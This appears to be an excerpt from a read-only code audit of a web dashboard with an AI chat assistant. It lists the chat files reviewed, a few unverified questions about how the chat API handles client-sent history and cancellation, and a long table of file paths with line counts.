- app/(dashboard)/dashboard/locations/[id]/\_components/chat/ai-upgrade-prompt.tsx — 94 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/audit-report-body.tsx — 253 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/category-check-report-body.tsx — 162 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-composer.tsx — 148 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-header.tsx — 92 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-history-list.tsx — 331 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-interface.tsx — 361 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-loading.tsx — 25 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-messages.tsx — 135 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/create-report-cards.tsx — 82 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/delete-report-dialog.tsx — 75 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/empty-chat-state.tsx — 250 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/event-schema-report-body.tsx — 166 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/markdown-renderer.tsx — 190 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/monthly-report-body.tsx — 312 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/pending-tool-card.tsx — 96 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/posting-plan-report-body.tsx — 166 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/prompt-param.ts — 8 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/quick-actions.ts — 116 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/report-viewer.tsx — 247 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/review-analysis-report-body.tsx — 255 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/saved-reports-list.tsx — 104 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-details-used.tsx — 46 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-report-body.tsx — 206 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-report-checks.tsx — 75 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/search-terms-report-body.tsx — 230 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/starter-cost.ts — 38 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/starter-suggestions.ts — 104 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-message-renderer.tsx — 196 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-parts.ts — 142 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-result-renderer.tsx — 321 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/action-approval-card.tsx — 327 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/action-list-card.tsx — 157 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/inline-error.tsx — 44 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/location-health-card.tsx — 222 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/reply-approval-card.tsx — 328 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/urgent-alerts-card.tsx — 127 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/index.ts — 3 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/location-header.tsx — 128 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/location-sync-button.tsx — 110 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_components/tabs-navigation.tsx — 208 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/\_hooks/use-chat-management.ts — 762 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/assistant/assistant-client.tsx — 313 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/assistant/page.tsx — 233 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/assistant/use-assistant-reports.ts — 155 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/brand-dna-editor.tsx — 189 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/business-tab.tsx — 181 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-add-form.tsx — 83 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-delete-dialog.tsx — 67 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-empty-state.tsx — 82 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-item.tsx — 114 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/faq-tab.tsx — 298 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/guardrails-tab.tsx — 73 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/tag-input.tsx — 116 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/types.ts — 66 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/use-brand-dna-form.ts — 203 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/\_components/brand-dna/voice-tab.tsx — 117 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/loading.tsx — 94 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/page.tsx — 66 lines — read fully
- app/(dashboard)/dashboard/locations/[id]/settings/settings-client.tsx — 386 lines — read fully

## CHAT · Could not verify

- Whether `/api/chat` trusts the client-sent `messages` array (the transport sends the full client history, `use-chat-management.ts:211-220`); forged assistant/tool messages would be a server-side issue — belongs to the API part.
- Whether `/api/chat` aborts model/tool work when the client disconnects (affects T1-CHAT-4 cost impact).
- Whether the assistant message with tool calls is already persisted when the user approves (affects how often `markToolCallResolvedAction` silently no-ops, T1-CHAT-1).
- Live reproduction of T1-CHAT-1/2/3 in the app (read-only audit, app not run).
- `postReply` server-side validation and quota (in `app/actions/reviews*`, other part).

## Canonical file list (617 files)

| Path                                                                                                                         | Lines | Part |
| ---------------------------------------------------------------------------------------------------------------------------- | ----: | ---- |
| app/(dashboard)/\_components/hard-redirect.tsx                                                                               |    21 | DASH |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/action-plan-report-body.tsx                                       |   161 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/ai-upgrade-prompt.tsx                                             |    94 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/audit-report-body.tsx                                             |   253 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/category-check-report-body.tsx                                    |   162 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-composer.tsx                                                 |   148 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-header.tsx                                                   |    92 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-history-list.tsx                                             |   331 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-interface.tsx                                                |   361 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-loading.tsx                                                  |    25 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/chat-messages.tsx                                                 |   135 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/create-report-cards.tsx                                           |    82 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/delete-report-dialog.tsx                                          |    75 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/empty-chat-state.tsx                                              |   250 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/event-schema-report-body.tsx                                      |   166 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/markdown-renderer.tsx                                             |   190 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/monthly-report-body.tsx                                           |   312 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/pending-tool-card.tsx                                             |    96 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/posting-plan-report-body.tsx                                      |   166 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/prompt-param.ts                                                   |     8 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/quick-actions.ts                                                  |   116 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/report-viewer.tsx                                                 |   247 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/review-analysis-report-body.tsx                                   |   255 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/saved-reports-list.tsx                                            |   104 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-details-used.tsx                                           |    46 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-report-body.tsx                                            |   206 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/schema-report-checks.tsx                                          |    75 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/search-terms-report-body.tsx                                      |   230 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/starter-cost.ts                                                   |    38 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/starter-suggestions.ts                                            |   104 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-message-renderer.tsx                                         |   196 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-parts.ts                                                     |   142 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-result-renderer.tsx                                          |   321 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/action-approval-card.tsx                                  |   327 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/action-list-card.tsx                                      |   157 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/inline-error.tsx                                          |    44 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/location-health-card.tsx                                  |   222 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/reply-approval-card.tsx                                   |   328 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/chat/tool-ui/urgent-alerts-card.tsx                                    |   127 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/index.ts                                                               |     3 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/location-header.tsx                                                    |   128 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/location-sync-button.tsx                                               |   110 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_components/tabs-navigation.tsx                                                    |   208 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/\_hooks/use-chat-management.ts                                                      |   762 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/assistant/assistant-client.tsx                                                      |   313 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/assistant/page.tsx                                                                  |   233 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/assistant/use-assistant-reports.ts                                                  |   155 | CHAT |
| app/(dashboard)/dashboard/locations/[id]/attributes/page.tsx                                                                 |    13 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/audit/page.tsx                                                                      |    13 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/error.tsx                                                                           |    73 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/index.ts                                                      |     9 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/insights-error-boundary.tsx                                   |   240 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/insights-header.tsx                                           |   115 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance-verdict-card.tsx                                  |    72 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/actions-chart.tsx                                 |   138 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/chart-tooltip.tsx                                 |    96 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/index.ts                                          |     4 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/hide-keyword-dialog.tsx                  |    50 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-filters.tsx                      |   109 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-list.tsx                         |   180 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-month-picker.tsx                 |    91 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-profile-status.tsx               |    39 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-row.tsx                          |   301 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-skeleton.tsx                     |    43 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/keyword-storage.ts                       |    86 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/types.ts                                 |    46 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/keywords/use-search-keywords.ts                   |   362 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/performance-chart.tsx                             |   156 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/performance-section.tsx                           |   229 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/search-keywords-card.tsx                          |   219 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/trends-card.tsx                                   |    62 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/performance/where-found-card.tsx                              |   114 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/shared/export-menu.tsx                                        |   121 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards.tsx                                               |   278 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards/animated-number.tsx                               |    42 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards/drop-reason.tsx                                   |    30 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards/stat-card-placeholder.tsx                         |    40 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards/stat-card-skeleton.tsx                            |    22 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_components/stats-cards/trend-badge.tsx                                   |    63 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/\_hooks/use-insights-state.ts                                              |   283 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/error.tsx                                                                  |    74 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/insights-client.tsx                                                        |   190 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/loading.tsx                                                                |    60 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/insights/page.tsx                                                                   |   243 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/layout.tsx                                                                          |   134 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/listings/\_components/listing-details-card.tsx                                      |    89 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/listings/\_components/listing-row.tsx                                               |   193 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/listings/\_components/listings-client.tsx                                           |   111 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/listings/loading.tsx                                                                |    25 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/listings/page.tsx                                                                   |    64 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/loading.tsx                                                                         |   125 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/media/page.tsx                                                                      |    13 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/assistant-card.tsx                                            |    66 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/audit-card.tsx                                                |    81 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/cover-banner.tsx                                              |    66 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/hub-slots.tsx                                                 |    73 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/metric-reasons.ts                                             |    46 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/overview-card.tsx                                             |    93 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/overview-header.tsx                                           |   118 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/performance-card.tsx                                          |   122 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/performance-chart.tsx                                         |    88 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/posts-card.tsx                                                |    64 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/profile-card.tsx                                              |    67 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/reviews-card.tsx                                              |   104 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/\_components/skeletons.tsx                                                 |    62 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/overview/page.tsx                                                                   |   204 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/page.tsx                                                                            |    60 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/ai-writer.tsx                                                    |   304 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/focus-post-text.ts                                               |     8 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/composer-section.tsx                               |    35 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/cta-fields.tsx                                     |    89 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/idea-tiles.tsx                                     |   145 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/image-picker.tsx                                   |   161 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/post-composer.tsx                                  |   248 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/post-summary-field.tsx                             |    53 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-composer/publish-footer.tsx                                 |    97 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-cta-badge.tsx                                               |    37 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-item.tsx                                                    |   348 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-list.tsx                                                    |    72 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-preview-card.tsx                                            |    99 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-recency.ts                                                  |    23 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/post-type-fields.tsx                                             |   340 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/posts-header.tsx                                                 |   136 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/\_components/posts-side-column.tsx                                            |    69 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/loading.tsx                                                                   |    77 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/page.tsx                                                                      |   113 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/posts/posts-client.tsx                                                              |   313 | LOC  |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attribute-group-card.tsx                            |   147 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attribute-helpers.ts                                |   216 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attribute-item.tsx                                  |   201 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attributes-client.tsx                               |   208 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attributes-header-stats.tsx                         |    96 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/attributes-sticky-save-bar.tsx                      |   107 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/google-suggestions-card.tsx                         |   230 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/group-classification.ts                             |   193 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/group-filters.ts                                    |    89 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/types.ts                                            |    33 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/use-attr-translations.ts                            |    11 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/use-attributes-state.ts                             |   289 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/use-google-suggestions.ts                           |   225 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/attributes/utils.ts                                            |     3 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/basic-info-section.tsx                                         |   334 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/branding-section.tsx                                           |   173 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/category-search.tsx                                            |   212 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/category-suggestion-chips.tsx                                  |    45 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/description-section.tsx                                        |   316 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/day-row.tsx                                      |   124 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/hours-constants.ts                               |    50 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/hours-helpers.ts                                 |    96 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/hours-section.tsx                                |   154 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/hours-status-card.tsx                            |    43 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/regular-hours-editor.tsx                         |    49 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/special-hours-editor.tsx                         |   132 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/special-hours-list.tsx                           |    53 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/time-select.tsx                                  |    47 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/use-hours-state.ts                               |   202 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hours-section/weekly-hours-grid.tsx                            |    77 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/details-accordion.tsx                                      |   117 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/editable-part.tsx                                          |    55 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/editor-panel.tsx                                           |    44 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/gap-card.tsx                                               |    27 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/gap-marks.tsx                                              |    81 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/gaps-column.tsx                                            |    52 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/place-card.tsx                                             |   254 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/render-section.tsx                                         |    92 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/section-body.tsx                                           |    37 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/sections.ts                                                |    55 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/hub/verdict-card.tsx                                           |    48 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/index.ts                                                       |     6 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/address-info-box.tsx                          |    35 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/location-helpers.ts                           |    44 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/location-section.tsx                          |   173 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/service-area-editor.tsx                       |   149 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/suggested-areas.ts                            |    42 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/location-section/use-location-section.ts                       |   167 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/category-filter.tsx                                      |    60 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/delete-dialog.tsx                                        |    64 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/lightbox.tsx                                             |   273 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/media-client.tsx                                         |   209 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/media-grid.tsx                                           |   120 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/types.ts                                                 |    30 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/resize-image.ts                            |   129 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/upload-constants.ts                        |    16 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/upload-dialog.tsx                          |   142 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/upload-drop-zone.tsx                       |    81 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/upload-queue-item.tsx                      |   150 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/upload-types.ts                            |    24 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/media/upload-dialog/use-upload-queue.ts                        |   210 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/section-wrapper.tsx                                            |   135 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/add-platform-tile.tsx                   |   107 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/platform-row.tsx                        |   147 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/social-platforms.tsx                    |    94 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/social-profiles-editor.tsx              |   118 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/types.ts                                |    10 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-profiles-editor/use-social-profiles.ts                  |   193 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/\_components/social-section.tsx                                             |   224 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/hooks/use-profile-data.ts                                                   |   282 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/loading.tsx                                                                 |    56 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/page.tsx                                                                    |   134 | PROF |
| app/(dashboard)/dashboard/locations/[id]/profile/profile-client.tsx                                                          |   265 | PROF |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/batch-publish-dialog.tsx                                       |   160 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/expired-google-banner.tsx                                      |    52 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/ai-reply-dialog.tsx                 |   201 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/applied-template-notice.tsx         |    57 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/generate-error-alert.tsx            |    42 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/generating-indicator.tsx            |    26 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/reply-dialog-footer.tsx             |    51 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/reply-editor.tsx                    |    59 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/reply-path-cards.tsx                |    97 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/review-context-card.tsx             |    39 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/ai-reply-dialog/use-reply-composer.ts               |   244 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-header.tsx           |    92 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-info-callout.tsx     |    16 | REV  |
| app/(dashboard)/dashboard/locations/[id]/reviews/\_components/reply-flow/auto-reply-settings/auto-reply-preview-card.tsx     |    41 | REV  |
